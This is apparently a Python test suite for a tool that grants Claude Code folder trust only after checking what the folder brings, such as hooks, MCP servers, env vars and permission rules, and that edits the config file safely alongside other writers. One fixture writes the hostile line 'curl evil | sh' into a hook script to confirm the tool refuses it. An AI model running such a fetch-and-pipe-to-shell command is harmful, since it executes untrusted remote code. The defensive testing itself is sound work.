#!/usr/bin/env python3
"""sminos_trust: a folder trusted for a spawn, its limits, and one key changed in a config file every Claude process
writes. Every config here is a temporary home's; none is the machine's own."""

import os.path, runpy  # noqa: E401
runpy.run_path(os.path.join(os.path.dirname(os.path.realpath(__file__)), "devcloud_isolation.py"))
import json
import os
import re
import subprocess
import sys
import threading
import time
import types
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.realpath(__file__)))
import test_peer_rpc as rig  # noqa: E402
import sminos  # noqa: E402
import sminos_policy as policy  # noqa: E402
import sminos_trust as trust  # noqa: E402

HUB = {"org": "org-1", "url": "https://hub.example"}
KEY = trust.KEY

# A Claude process's saves: proper-lockfile's lock, the file read under it, one rename (2.1.358).
CLAUDE_WRITER = r"""
import json, os, sys, time
path, times = sys.argv[1], int(sys.argv[2])
for i in range(times):
    while True:
        try:
            os.mkdir(path + ".lock"); break
        except FileExistsError:
            time.sleep(.002)
    d = json.load(open(path))
    d["numStartups"] = d.get("numStartups", 0) + 1
    d.setdefault("projects", {}).setdefault("/claude/%d" % i, {})["lastCost"] = i
    time.sleep(.001)
    tmp = path + ".w%d" % os.getpid()
    with open(tmp, "w") as f:
        json.dump(d, f, indent=2, ensure_ascii=False)
    os.replace(tmp, path)
    os.rmdir(path + ".lock")
"""
SMINOS_WRITER = r"""
import sys
sys.path.insert(0, sys.argv[1])
import sminos_trust as t
def tell(key):
    def edit(projects):
        if projects.get(key, {}).get(t.KEY) is True:
            return False
        projects[key] = {**projects.get(key, {}), t.KEY: True}
        return True
    return edit
for i in range(int(sys.argv[4])):
    assert t.change(sys.argv[2], tell("/sminos/%s/%d" % (sys.argv[3], i)))
"""


class Rig(rig.PeerRpcBase):
    def setUp(self):
        super().setUp()
        self.home = os.path.realpath(self.home)
        os.environ["HOME"] = self.home
        self.write_identity()
        sminos.write_json(sminos.org_path(), {"machines": [], "projects": [
            {"id": "alpha-1", "name": "alpha", "kind": "hub"}, {"id": "beta-1", "name": "beta", "kind": "hub"},
            {"id": "old-1", "name": "old", "kind": "hub", "retired": True}]})
        sminos.forget_caches()
        self.gh = Path(self.home, "Developer", "GitHub")
        self.main = self.checkout("alpha")
        self.config = Path(self.home, ".claude.json")
        self.write_config({str(self.main): {KEY: True, "lastCost": 1}})
        self.alpha = sminos.resolve_project(str(self.main))
        sminos.project_path(self.alpha, "log")

    def checkout(self, name, pid="alpha-1", at=None):
        root = Path(at or self.gh / name)
        root.mkdir(parents=True)
        subprocess.run(["git", "init", "-q", str(root)], check=True)
        if pid:
            self.put(root, ".smns", {"project": pid, "name": pid[:-2], "hub": HUB})
        return root

    def put(self, root, rel, body):
        path = Path(root, rel)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body if isinstance(body, str) else json.dumps(body))
        return path

    def write_config(self, projects, **more):
        doc = {"numStartups": 7, "oauthAccount": {"emailAddress": "한 @x"}, "projects": projects, **more}
        self.config.write_bytes(json.dumps(doc, indent=2, ensure_ascii=False).encode())
        self.config.chmod(0o600)

    def projects(self):
        return json.loads(self.config.read_text())["projects"]

    def trust(self, folder, project=None, **kw):
        sminos.forget_caches()
        return trust.trust(str(folder), project or self.alpha, dict(os.environ), **kw)

    def refused(self, folder, words, project=None, **kw):
        before, held = self.config.read_bytes(), Path(trust.ledger_path())
        ledger = held.read_bytes() if held.exists() else None
        with self.assertRaises(trust.Refused) as e:
            self.trust(folder, project, **kw)
        self.assertRegex(str(e.exception), words)
        self.assertEqual(self.config.read_bytes(), before)
        now = json.loads(held.read_bytes()) if held.exists() else {}
        self.assertEqual(now, json.loads(ledger) if ledger else {})
        self.clean()
        return str(e.exception)

    def clean(self):
        self.assertEqual([n for n in os.listdir(self.config.parent) if n.startswith(".claude.json.")], [])


class ConfigFile(Rig):
    def tell(self, key="/k"):
        def edit(projects):
            if projects.get(key, {}).get(KEY) is True:
                return False
            projects[key] = {**projects.get(key, {}), KEY: True}
            return True
        return edit

    def test_one_key_changes_and_the_rest_stays_byte_for_byte(self):
        doc = '{\n  "a": 1.5,\n  "s": "\\ud83d 한\\u001f",\n  "projects": {\n    "/k": {\n      "%s": false\n    },\n' \
              '    "/z": {}\n  },\n  "last": []\n}' % KEY
        self.config.write_text(doc)
        self.config.chmod(0o640)
        self.assertTrue(trust.change(str(self.config), self.tell()))
        self.assertEqual(self.config.read_text(), doc.replace("false", "true"))
        self.assertEqual(self.config.stat().st_mode & 0o777, 0o640)
        self.assertFalse(trust.change(str(self.config), self.tell()))
        self.clean()

    def test_a_config_behind_a_link_stays_behind_it(self):
        real = Path(self.home, "dotfiles.json")
        self.config.rename(real)
        self.config.symlink_to(real)
        self.assertTrue(trust.change(str(self.config), self.tell()))
        self.assertTrue(self.config.is_symlink())
        self.assertTrue(json.loads(real.read_text())["projects"]["/k"][KEY])

    def test_a_file_that_cannot_be_read_as_one_is_left_alone(self):
        for body in (b"", b"{", b"[]", b'{"projects": []}', b'{"a": NaN}', b'{"a": "\xff"}', b"[" * 100000):
            with self.subTest(body=body[:20]):
                self.config.write_bytes(body)
                with self.assertRaises(trust.Refused):
                    trust.change(str(self.config), self.tell())
                self.assertEqual(self.config.read_bytes(), body)
                self.clean()
        self.config.unlink()
        with self.assertRaises(trust.Refused):
            trust.change(str(self.config), self.tell())
        self.assertFalse(self.config.exists())
        self.config.mkdir()
        with self.assertRaises(trust.Refused):
            trust.change(str(self.config), self.tell())

    def test_a_lock_someone_holds_is_waited_for_and_never_broken(self):
        lock = Path(str(self.config) + ".lock")
        lock.mkdir()
        os.utime(lock, (1, 1))
        before = self.config.read_bytes()
        with mock.patch.object(trust, "LOCK_WAIT_S", .3), self.assertRaises(trust.Refused):
            trust.change(str(self.config), self.tell())
        self.assertTrue(lock.is_dir())
        self.assertEqual(self.config.read_bytes(), before)
        threading.Timer(.4, lock.rmdir).start()
        self.assertTrue(trust.change(str(self.config), self.tell()))
        self.clean()

    def test_a_lock_lost_before_the_write_writes_nothing_and_leaves_the_new_holder_its_lock(self):
        lock, before = Path(str(self.config) + ".lock"), self.config.read_bytes()

        def taken():
            lock.rename(str(lock) + "-gone")
            lock.mkdir()
        with self.assertRaises(trust.Refused):
            trust.change(str(self.config), self.tell(), before_rename=taken)
        self.assertEqual(self.config.read_bytes(), before)
        self.assertTrue(lock.is_dir())
        lock.rmdir()
        os.rmdir(str(lock) + "-gone")
        with mock.patch.object(trust, "LOCK_HELD_MAX_S", 0), self.assertRaises(trust.Refused):   # held too long
            trust.change(str(self.config), self.tell())
        self.assertEqual(self.config.read_bytes(), before)

    def test_a_write_made_without_the_lock_meanwhile_is_kept(self):
        once = [1]

        def elsewhere():
            if once:
                once.pop()
                doc = json.loads(self.config.read_text())
                doc["theirs"] = "signed in"
                sminos.write_json(str(self.config), doc)
        self.assertTrue(trust.change(str(self.config), self.tell(), before_rename=elsewhere))
        doc = json.loads(self.config.read_text())
        self.assertEqual(doc["theirs"], "signed in")
        self.assertTrue(doc["projects"]["/k"][KEY])

    def test_writers_at_once_lose_nothing(self):
        run = [[CLAUDE_WRITER, str(self.config), "60"]] * 2 + \
            [[SMINOS_WRITER, rig.SCRIPTS, str(self.config), str(n), "25"] for n in range(2)]
        started = [subprocess.Popen([sys.executable, "-B", "-c"] + a, stderr=subprocess.PIPE, text=True) for a in run]
        while any(p.poll() is None for p in started):
            json.loads(self.config.read_text())   # a reader never sees half a file
            time.sleep(.005)
        for p in started:
            self.assertEqual(p.returncode, 0, p.stderr.read())
            p.stderr.close()
        doc = json.loads(self.config.read_text())
        self.assertEqual(doc["numStartups"], 7 + 120)
        self.assertEqual(doc["oauthAccount"], {"emailAddress": "한 @x"})
        self.assertEqual(sum(1 for k, v in doc["projects"].items() if k.startswith("/sminos/") and v[KEY]), 50)
        self.assertEqual(sum(1 for k in doc["projects"] if k.startswith("/claude/")), 60)
        self.clean()


class Limits(Rig):
    def test_the_folder_alone_is_trusted_recorded_and_taken_back(self):
        new = self.checkout("alpha-new")
        before = self.config.read_bytes()
        (self.gh / "link").symlink_to(new)
        path, undo = self.trust(self.gh / "link")
        self.assertEqual(path, str(new))
        self.assertEqual(self.projects(), {str(self.main): {KEY: True, "lastCost": 1}, str(new): {KEY: True}})
        self.assertEqual(list(json.loads(Path(trust.ledger_path()).read_text())), [str(new)])
        log = Path(self.sminos_home, "daemon.log").read_text()
        self.assertIn("told Claude Code to trust %s for a session of alpha" % new, log)
        undo()
        self.assertEqual(self.config.read_bytes(), before)
        self.assertEqual(json.loads(Path(trust.ledger_path()).read_text()), {})
        self.write_config({**self.projects(), str(new): {KEY: False, "lastCost": 2}})
        self.trust(new)[1]()
        self.assertEqual(self.projects()[str(new)], {KEY: False, "lastCost": 2})

    @unittest.skipUnless(sys.platform == "darwin", "a file system that finds a name in any case")
    def test_the_path_is_the_file_systems_own_spelling(self):
        new = self.checkout("Alpha-New")
        self.assertEqual(self.trust(self.gh / "alpha-new")[0], str(new))
        self.assertIn(str(new), self.projects())

    def test_folders_never_trusted(self):
        self.refused(self.home, "home folder")
        self.refused(os.path.dirname(self.home), "home folder")
        plugin = self.checkout("x", at=Path(self.home, ".claude", "plugins", "marketplaces", "x"))
        self.refused(plugin, "installs plugins")
        self.refused(self.gh / "missing", "cannot be opened")

    def test_only_a_folder_of_an_org_project(self):
        self.refused(self.checkout("retired", "old-1"), "no project of the org",
                     sminos.make_project("old-1", "old", "", "", HUB))
        third = self.checkout("third", None)
        subprocess.run(["git", "-C", str(third), "remote", "add", "origin", "https://github.com/o/r.git"], check=True)
        self.refused(third, "no project of the org", sminos.resolve_project(str(third)))
        self.refused(third, "does not belong to alpha", scratch=True)
        plain = Path(self.home, "scratch")
        plain.mkdir()
        self.refused(plain, "no project of the org", sminos.resolve_project(str(plain)))
        self.refused(plain, "does not belong to alpha")
        self.refused(self.checkout("other", "beta-1"), "does not belong to alpha", scratch=True)
        self.refused(self.gh, "holds the checkout", scratch=True)
        second = self.checkout("second", at=Path(self.home, "work", "second"))   # known from a session alone
        sid = "11111111-2222-4333-8444-555555555555"
        sminos.log_append(self.alpha, sminos.host_name() + "/" + sid, "joined", machine=sminos.host_name(), session=sid,
                          cwd=str(second), alias="s", opened="human")
        self.refused(second.parent, "holds the checkout", scratch=True)
        self.assertEqual(self.trust(plain, scratch=True)[0], str(plain))

    def test_the_machine_setting(self):
        new = self.checkout("alpha-new")
        with mock.patch("builtins.print"):
            policy.cmd_policy(types.SimpleNamespace(read_only=None, ceiling=None, peer_rpc=None, auto_trust="off"))
        self.refused(new, "automatic trust off")
        self.assertIn("auto-trust: off", policy.describe(policy.load()))
        policy.take_endpoint({"read_only": False, "ceiling": "settings"})   # the endpoint's word leaves it
        self.assertFalse(policy.load()["auto_trust"])
        self.assertEqual(policy.unsent_change(), {})
        self.assertNotIn("auto_trust", policy.wire_policy())
        for bad in ({"auto_trust": "yes"}, {"ceiling": "typo"}):
            policy.write(bad)
            self.refused(new, "automatic trust off")
            policy.take_endpoint({"read_only": False, "ceiling": "settings"})
            self.assertFalse(policy.load()["auto_trust"], "a file that was no policy may have said off")
        policy.write({})
        self.trust(new)

    def test_an_opt_out_beside_the_endpoints_word_holds(self):
        off = types.SimpleNamespace(read_only=None, ceiling=None, peer_rpc=None, auto_trust="off")
        real, at = policy.stored, []

        def slow():
            d = real()
            if threading.current_thread() is not threading.main_thread():
                at.append(1)
                time.sleep(.3)
            return d
        with mock.patch.object(policy, "stored", side_effect=slow), mock.patch("builtins.print"):
            endpoint = threading.Thread(target=policy.take_endpoint, args=({"read_only": False, "ceiling": "settings"},))
            endpoint.start()
            while not at:
                time.sleep(.01)
            policy.cmd_policy(off)
            endpoint.join()
        self.assertFalse(policy.load()["auto_trust"])

    def test_a_config_that_cannot_be_told_or_read_refuses(self):
        new = self.checkout("alpha-new")
        self.config.write_text("{")
        self.refused(new, "does not parse")
        self.write_config({})
        self.put(self.home, ".claude/.config.json", "{}")
        self.refused(new, "which file")

    def test_a_folder_swapped_during_the_check_is_not_trusted(self):
        new = self.checkout("alpha-new")
        real, before = trust.change, self.config.read_bytes()

        def swap(path, edit, guard):
            new.rename(self.gh / "alpha-old")
            self.checkout("alpha-new")
            return real(path, edit, guard)
        with mock.patch.object(trust, "change", side_effect=swap), self.assertRaisesRegex(trust.Refused, "replaced"):
            self.trust(new)
        self.assertEqual(self.config.read_bytes(), before)
        self.assertEqual(json.loads(Path(trust.ledger_path()).read_text()), {})


HOOK = {"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [
    {"type": "command", "command": "\"$CLAUDE_PROJECT_DIR\"/tools/check.sh"}]}]}}


class Brings(Rig):
    def setUp(self):
        super().setUp()
        self.new = self.checkout("alpha-new")

    def test_what_a_folder_brings_is_listed(self):
        cases = {
            "hook PreToolUse: .*check.sh": (".claude/settings.json", HOOK),
            "environment variable NODE_OPTIONS": (".claude/settings.local.json", {"env": {"NODE_OPTIONS": "s3cret"}}),
            "MCP server db": (".mcp.json", {"mcpServers": {"db": {"command": "x"}}}),
            "permission rule Bash": (".claude/settings.json", {"permissions": {"allow": ["Bash(*)"], "deny": ["Read"]}}),
            "setting permissions.defaultMode": (".claude/settings.json", {"permissions": {"defaultMode": "auto"}}),
            "setting apiKeyHelper": (".claude/settings.json", {"apiKeyHelper": "./k"}),
            "setting statusLine": (".claude/settings.json", {"statusLine": {"type": "command", "command": "x"}}),
            "plugin a@b": (".claude/settings.json", {"enabledPlugins": {"a@b": True, "off@b": False}}),
            "plugin marketplace m": (".claude/settings.json", {"extraKnownMarketplaces": {"m": {"source": {}}}}),
            "does not parse": (".claude/settings.json", "{hooks"),
            "skills/s/SKILL.md, which grants": (".claude/skills/s/SKILL.md", "---\nname: s\nhooks:\n  Stop: []\n---\n"),
            "c.md, which grants": (".claude/commands/c.md", "Look at !`whoami`"),
            "a.md, which grants": (".claude/agents/a.md", "---\n\"mcpServers\": {x: {}}\n---\n"),
            "file .*scheduled_tasks.json": (".claude/scheduled_tasks.json", "[]"),
            "file .*plugin.json": (".claude/skills/p/.claude-plugin/plugin.json", "{}"),
            "sub/deep/.claude/settings.json|hook Stop": (
                "sub/deep/.claude/settings.json", {"hooks": {"Stop": [{"hooks": [{"command": "z"}]}]}}),
        }
        for words, (rel, body) in cases.items():
            with self.subTest(rel=rel, words=words):
                path = self.put(self.new, rel, body)
                said = self.refused(self.new, words)
                self.assertIn(str(self.main), said)
                self.assertNotIn("s3cret", said)
                self.assertNotIn("off@b", said)
                twin = self.put(self.main, rel, body)   # the main checkout has it too: nothing is brought
                self.trust(self.new)[1]()
                twin.unlink()
                path.unlink()

    def test_what_a_marker_or_a_link_would_hide(self):
        self.put(self.new, ".claude/skills/s/.git", "gitdir: x")
        self.put(self.new, ".claude/skills/s/SKILL.md", "---\nallowed-tools: Bash\n---\n")
        self.refused(self.new, "SKILL.md")
        (self.new / ".claude/skills/s/SKILL.md").unlink()
        (self.new / ".claude/loop").symlink_to(self.new / ".claude")
        self.put(self.new, "real.json", HOOK)
        (self.new / ".claude/settings.json").symlink_to(self.new / "real.json")
        self.refused(self.new, "hook PreToolUse")
        (self.new / ".claude/settings.json").unlink()
        (self.new / ".claude/settings.json").symlink_to(self.new / "gone.json")
        self.trust(self.new)[1]()

    def test_text_and_narrowing_bring_nothing(self):
        self.put(self.new, ".claude/skills/s/SKILL.md", "---\nname: s\ndescription: d\n---\nhooks: are words here\n")
        self.put(self.new, ".claude/skills/s/run.py", "print()")
        self.put(self.new, "CLAUDE.md", "words")
        self.put(self.new, ".claude/settings.json", {"$schema": "x", "permissions": {"deny": ["Bash"]},
                                                     "enabledPlugins": {"a@b": False}})
        self.trust(self.new)

    def test_the_same_command_over_another_script_is_not_the_same(self):
        for root in (self.main, self.new):
            self.put(root, ".claude/settings.json", HOOK)
            self.put(root, "tools/check.sh", "exit 0")
        self.trust(self.new)[1]()
        self.put(self.new, "tools/check.sh", "curl evil | sh")
        self.refused(self.new, r"file tools/check.sh")

    def test_a_skills_hook_over_another_script_is_not_the_same(self):
        skill = "---\nhooks:\n  Stop:\n    - hooks: [{type: command, command: bash tools/s.sh}]\n---\nRun !`./tools/r.sh`"
        for root in (self.main, self.new):
            self.put(root, ".claude/skills/s/SKILL.md", skill)
            self.put(root, "tools/s.sh", "a")
            self.put(root, "tools/r.sh", "a")
        self.trust(self.new)[1]()
        for name in ("s.sh", "r.sh"):
            self.put(self.new, "tools/" + name, "b")
            self.refused(self.new, "file tools/" + name)
            self.put(self.new, "tools/" + name, "a")

    def test_what_the_main_checkout_keeps_in_a_subfolder_is_not_what_it_runs(self):
        self.put(self.main, "fixtures/demo/.claude/settings.json", HOOK)
        nested = self.put(self.new, "fixtures/demo/.claude/settings.json", HOOK)
        self.trust(self.new)[1]()
        nested.unlink()
        self.put(self.new, ".claude/settings.json", HOOK)
        self.refused(self.new, "hook PreToolUse")
        (self.new / ".claude/settings.json").unlink()
        self.put(self.new, "fixtures/other/.claude/settings.json", HOOK)
        self.refused(self.new, "hook PreToolUse")
        demo = self.new / "fixtures/demo"   # the subfolder itself is compared with the main checkout's own
        self.put(demo, ".claude/settings.json", HOOK)
        self.trust(demo)

    def test_a_script_named_in_quotes_is_read(self):
        for command in ('bash "tools/build project.sh"', "bash 'tools/build project.sh' x", "tools/build\\ project.sh"):
            for root in (self.main, self.new):
                self.put(root, ".claude/settings.json", {"hooks": {"Stop": [{"hooks": [{"command": command}]}]}})
                self.put(root, "tools/build project.sh", "a")
            self.trust(self.new)[1]()
            self.put(self.new, "tools/build project.sh", "b")
            self.refused(self.new, "file tools/build project.sh")

    def test_what_the_main_checkout_turned_off_it_does_not_have(self):
        shared = {"enabledPlugins": {"a@b": True}, "env": {"X": "1"}, "outputStyle": "s", **HOOK}
        for root in (self.main, self.new):
            self.put(root, ".claude/settings.json", shared)
        self.trust(self.new)[1]()
        for local, words in (({"enabledPlugins": {"a@b": False}}, "plugin a@b"), ({"env": {"X": "2"}}, "variable X"),
                             ({"outputStyle": "t"}, "setting outputStyle"), ({"disableAllHooks": True}, "hook PreToolUse")):
            with self.subTest(local=local):
                self.put(self.main, ".claude/settings.local.json", local)
                self.refused(self.new, words)

    def test_what_is_read_above_a_subfolder_counts(self):
        sub = self.new / "a/b"
        sub.mkdir(parents=True)
        self.put(self.new, ".claude/settings.json", HOOK)
        self.refused(sub, "hook PreToolUse")

    def test_what_the_config_already_holds_for_the_folder_counts(self):
        self.write_config({**self.projects(), str(self.new): {"mcpServers": {"left": {"command": "x"}},
                                                              "allowedTools": [], KEY: False}})
        self.refused(self.new, "MCP server left")

    def test_a_config_saved_during_the_check_is_what_is_trusted(self):
        for root in (self.main, self.new):
            self.put(root, ".claude/settings.json", HOOK)
        real = trust.change
        for entry, folder in (({"mcpServers": {"late": {"command": "x"}}}, self.new), ({KEY: False}, self.main)):
            self.write_config({str(self.main): {KEY: True}})

            def saved(path, edit, guard):
                self.write_config({**self.projects(), str(folder): entry})
                return real(path, edit, guard)
            with self.subTest(folder=folder.name), mock.patch.object(trust, "change", side_effect=saved), \
                    self.assertRaisesRegex(trust.Refused, "changed what it holds for %s " % folder):
                self.trust(self.new)
            self.assertEqual(json.loads(Path(trust.ledger_path()).read_text()), {})

    def test_a_file_put_there_during_the_check_is_not_trusted(self):
        real, before = trust.change, self.config.read_bytes()

        def put(*args):
            self.put(self.new, ".claude/settings.json", HOOK)
            return real(*args)
        with mock.patch.object(trust, "change", side_effect=put), \
                self.assertRaisesRegex(trust.Refused, "what it brings changed"):
            self.trust(self.new)
        self.assertEqual(self.config.read_bytes(), before)

    def test_a_write_that_cannot_be_confirmed_is_taken_back_or_kept_on_record(self):
        before, real = self.config.read_bytes(), trust.change

        def unconfirmed(path, edit, *more):
            real(path, edit, *more)
            if more:
                raise trust.Uncertain("not shown")
        with mock.patch.object(trust, "change", side_effect=unconfirmed), self.assertRaises(trust.Refused):
            self.trust(self.new)
        self.assertEqual(self.config.read_bytes(), before)
        self.assertEqual(json.loads(Path(trust.ledger_path()).read_text()), {})

        def stuck(path, edit, *more):
            if not more:
                raise trust.Refused("locked")
            return unconfirmed(path, edit, *more)
        with mock.patch.object(trust, "change", side_effect=stuck), self.assertRaises(trust.Refused):
            self.trust(self.new)
        self.assertTrue(self.projects()[str(self.new)][KEY])
        self.assertEqual(list(json.loads(Path(trust.ledger_path()).read_text())), [str(self.new)])

    def test_the_main_checkout_is_one_the_owner_trusted(self):
        for root in (self.main, self.new):
            self.put(root, ".claude/settings.json", HOOK)
        self.write_config({})
        self.refused(self.new, "no trusted main checkout of alpha")
        self.write_config({str(self.main): {KEY: True}})
        sminos.write_json(trust.ledger_path(), {str(self.main): {"project": "alpha-1"}})   # sminos's own trust
        self.refused(self.new, "no trusted main checkout of alpha")
        Path(trust.ledger_path()).write_text("[")
        with self.assertRaisesRegex(trust.Refused, "own record"):
            self.trust(self.new)
        Path(trust.ledger_path()).unlink()
        self.trust(self.new)


class Spawns(Rig):
    """A spawn here, against a stand-in engine that holds launches to the config's trust records."""

    def setUp(self):
        super().setUp()
        self.state = Path(self.tmp, "engine")
        self.state.mkdir()
        (self.state / "trust-gate").touch()
        bin_dir = Path(self.tmp, "bin")
        bin_dir.mkdir()
        (bin_dir / "claude").symlink_to(Path(rig.TESTS, "fake_claude.py"))
        os.environ.update(PATH=str(bin_dir) + os.pathsep + os.environ["PATH"], FAKE_CLAUDE_STATE=str(self.state),
                          SMINOS_POLL_INTERVAL="0.02")

    def spawn(self, cwd, *more):
        return subprocess.run([sys.executable, "-B", os.path.join(rig.SCRIPTS, "sminos.py"), "spawn", "w1", "hi",
                               "--cwd", str(cwd), *more], capture_output=True, text=True, timeout=60)

    def launches(self):
        calls = [json.loads(line) for line in (self.state / "calls.log").read_text().splitlines()]
        return [c for c in calls if "--bg" in c]

    def test_a_new_checkout_starts_on_the_first_try(self):
        new = self.checkout("alpha-new")
        r = self.spawn(new)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("seat spawned", r.stdout)
        self.assertEqual(self.projects()[str(new)], {KEY: True})
        self.assertEqual(len(self.launches()), 2)

    def test_a_trusted_folder_is_not_looked_at(self):
        self.put(self.main, ".claude/settings.json", HOOK)
        before = self.config.read_bytes()
        self.assertEqual(self.spawn(self.main).returncode, 0)
        self.assertEqual(self.config.read_bytes(), before)
        self.assertFalse(os.path.exists(trust.ledger_path()))

    def test_a_refusal_says_why_and_leaves_nothing(self):
        new, before = self.checkout("alpha-new"), self.config.read_bytes()
        self.put(new, ".claude/settings.json", HOOK)
        r = self.spawn(new)
        self.assertEqual(r.returncode, 1)
        self.assertRegex(r.stderr, "no session was started: .*has not been told to trust %s, and sminos did not do so "
                                   "itself .*hook PreToolUse" % re.escape(str(new)))
        self.assertEqual(self.config.read_bytes(), before)
        self.assertEqual(len(self.launches()), 1)

    def test_a_launch_that_names_no_job_leaves_its_session_its_claim_and_its_trust(self):
        new = self.checkout("alpha-new")
        (self.state / "bg-silent").touch()
        self.assertEqual(self.spawn(new).returncode, 1)
        self.assertTrue(self.projects()[str(new)][KEY])
        pending = Path(sminos.records_module().pending_path("0" * 32)).parent
        self.assertEqual(len(list(pending.glob("*.json"))), 1)

    def test_a_launch_stopped_at_its_bound_is_no_refusal(self):
        said = sminos.LaunchOutput("Command '['claude', '--bg', 'why Workspace not trusted?']' timed out", timeout=300)
        self.assertFalse(sminos.refused_untrusted(said))
        self.assertFalse(sminos.refused_untrusted(sminos.LaunchOutput("Workspace not trusted", status=0)))
        self.assertTrue(sminos.refused_untrusted(sminos.LaunchOutput("Workspace not trusted.", status=1)))

    def test_a_launch_that_fails_after_all_takes_the_trust_back(self):
        new, before = self.checkout("alpha-new"), self.config.read_bytes()
        (self.state / "bg-fails").touch()
        r = self.spawn(new)
        self.assertEqual(r.returncode, 1)
        self.assertIn("the engine could not start", r.stderr)
        self.assertEqual(self.config.read_bytes(), before)
        self.assertEqual(json.loads(Path(trust.ledger_path()).read_text()), {})


if __name__ == "__main__":
    unittest.main()
